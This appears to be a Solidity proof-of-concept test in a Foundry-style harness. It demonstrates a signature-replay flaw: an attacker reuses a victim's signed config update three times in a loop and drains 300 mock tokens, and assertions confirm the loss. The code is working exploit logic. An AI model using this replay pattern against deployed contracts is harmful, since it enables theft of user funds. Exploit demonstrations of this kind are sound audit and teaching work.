// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_268_L05_r1 is ExhibitHarness {
    uint256 private constant ALICE_PK = 0xA11CE;
    address private constant BOB = address(0xB0B);
    string private constant CONFIG = "updated-config";
    string private constant SERVER = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        (address alice, bytes32 requestID, bytes memory sig) = _setup();

        _victim(alice);
        _attacker(BOB);
        _protocol(address(blueprint));

        uint256 beforeBal = mockToken.balanceOf(alice);
        _replay(requestID, sig);
        uint256 afterBal = mockToken.balanceOf(alice);

        assertLt(afterBal, beforeBal, "victim not drained");
        assertEq(beforeBal - afterBal, 300, "unexpected drain");
    }

    function _setup() private returns (address alice, bytes32 requestID, bytes memory sig) {
        alice = vm.addr(ALICE_PK);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100);

        mockToken.mint(alice, 1000);
        vm.prank(alice);
        mockToken.approve(address(blueprint), 1000);

        vm.prank(alice);
        requestID = blueprint.createAgentWithToken(
            projectId, "proposal", workerAddress, "server", address(mockToken)
        );

        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, CONFIG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ALICE_PK, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function _replay(bytes32 requestID, bytes memory sig) private {
        vm.startPrank(BOB);
        for (uint256 i = 0; i < 3; i++) {
            blueprint.updateWorkerDeploymentConfigWithSig(
                address(mockToken), projectId, requestID, CONFIG, sig
            );
        }
        vm.stopPrank();
    }
}
